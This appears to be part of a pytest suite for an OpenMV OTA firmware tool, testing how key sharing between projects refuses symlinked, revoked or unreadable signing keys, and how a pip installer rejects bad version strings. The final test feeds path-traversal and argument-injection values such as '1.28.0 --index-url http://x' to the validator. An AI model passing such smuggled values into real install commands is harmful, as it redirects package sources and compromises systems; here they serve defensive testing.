            ota=True, ota_keys=2, factory_keys=1)
    secret = tmp_path / "credentials"
    secret.write_text("aws_secret_access_key = hunter2")
    stock = tmp_path / "stock"
    if planted == "keys/private/ota-pem":
        target = sorted((stock / "keys" / "private").glob("ota-*.pem"))[0]
    else:
        target = stock / planted
    if target.is_dir():
        shutil.move(str(target), str(tmp_path / "moved-private"))
        target.symlink_to(tmp_path / "moved-private")
    else:
        target.unlink()
        target.symlink_to(secret)
    with pytest.raises(ProjectError, match="is a link"):
        _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "acme",
                ota=True, keys_from=stock)
    assert not any("hunter2" in p.read_text(errors="replace")
                   for p in (tmp_path / "acme").rglob("*") if p.is_file())


def test_keys_from_rejects_itself(tmp_path, make_firmware, make_sdk):
    repo = make_firmware()
    _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "stock",
            ota=True, ota_keys=2, factory_keys=1)
    with pytest.raises(ProjectError, match="cannot be this project"):
        _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "stock",
                ota=True, force=True, keys_from=tmp_path / "stock")


def test_dev_keys_from_needs_a_dev_source(tmp_path, make_firmware, make_sdk, tmp_path_factory):
    """A throwaway passphrase would produce PEMs this project cannot open, so --dev takes
    the source's cached one -- and says so plainly when there is none to take."""
    repo = make_firmware()
    src, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "stock",
                     ota=True, ota_keys=2, factory_keys=1, dev=False,
                     key_passphrase="hunter2hunter2")
    with pytest.raises(ProjectError, match="needs the source project to be a dev project"):
        _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "acme",
                ota=True, keys_from=src)


def test_keys_from_refuses_a_source_it_cannot_actually_sign_with(tmp_path, make_firmware,
                                                                 make_sdk):
    """Two ways a source looks shareable and is not: a trusted set with no live OTA key,
    and one with no private material at all. Both are refused here rather than at the
    first publish, which is a long way from the decision that caused them."""
    from openmv_ota.ota.keys import read_trusted_keys, write_trusted_keys

    repo = make_firmware()
    src, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "stock",
                     ota=True, ota_keys=2, factory_keys=1)
    paths = proj.ProjectPaths(src)

    # every OTA key revoked -- nothing left to sign with
    entries = read_trusted_keys(paths.trusted_keys)
    for k in entries:
        if k.role == "ota":
            k.revoked = True
    write_trusted_keys(paths.trusted_keys, entries)
    with pytest.raises(ProjectError, match="no usable OTA signing key"):
        _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "a",
                ota=True, keys_from=src)

    # public set only: the private PEMs were never shared
    write_trusted_keys(paths.trusted_keys, [k for k in entries if not (k.role == "ota")]
                       + [_unrevoke(k) for k in entries if k.role == "ota"])
    for pem in paths.private_keys_dir.glob("*.pem"):
        pem.unlink()
    with pytest.raises(ProjectError, match="no private keys to share"):
        _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "b",
                ota=True, keys_from=src)


def _unrevoke(k):
    k.revoked = False
    return k


def test_keys_from_says_which_decision_made_the_keys_unreadable(tmp_path, make_firmware,
                                                                make_sdk):
    """A wrong passphrase surfaces as a key file that will not open, which points at the
    file rather than at the sharing decision that made it someone else's."""
    repo = make_firmware()
    src, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "stock",
                     ota=True, ota_keys=2, factory_keys=1, dev=False,
                     key_passphrase="correct-horse-battery")
    with pytest.raises(ProjectError, match="encrypted with the passphrase they were minted"):
        _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "acme",
                ota=True, dev=False, key_passphrase="a-different-one", keys_from=src)


def test_keys_from_a_source_with_no_payload_keys_says_what_that_costs(tmp_path, make_firmware,
                                                                      make_sdk):
    """Signing keys shared, payload keys minted fresh -- which means cameras built from the
    source cannot decrypt what this project publishes. Worth a warning, not a refusal:
    payload encryption is optional and a project may not be using it."""
    from openmv_ota.project import payload_keys

    repo = make_firmware()
    src, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "stock",
                     ota=True, ota_keys=2, factory_keys=1)
    payload_keys.path_for(proj.ProjectPaths(src).private_keys_dir).unlink()
    _dst, (_lock, warnings) = _create(tmp_path, make_firmware, make_sdk, repo=repo,
                                      root=tmp_path / "acme", ota=True, keys_from=src)
    assert any("minted its own" in w and "not be decryptable" in w for w in warnings)


@pytest.mark.parametrize("version", ["/../evil", "1.28.0 --index-url http://x", "../x", 7, "1"])
def test_ensure_mpy_cross_takes_only_a_version(monkeypatch, capsys, version):
    """The lock file names the version, and pip builds a spec that reads as a path."""
    monkeypatch.setattr(proj, "_mpy_cross_installed", lambda: False)
    called = []
    monkeypatch.setattr(proj.gitrepo, "pip_install", lambda s: called.append(s))
    proj._ensure_mpy_cross(version)
    assert called == [] and "not a version" in capsys.readouterr().err
    proj._ensure_mpy_cross("1.29.0-preview")
    assert called == ["mpy-cross==1.29.0-preview"]
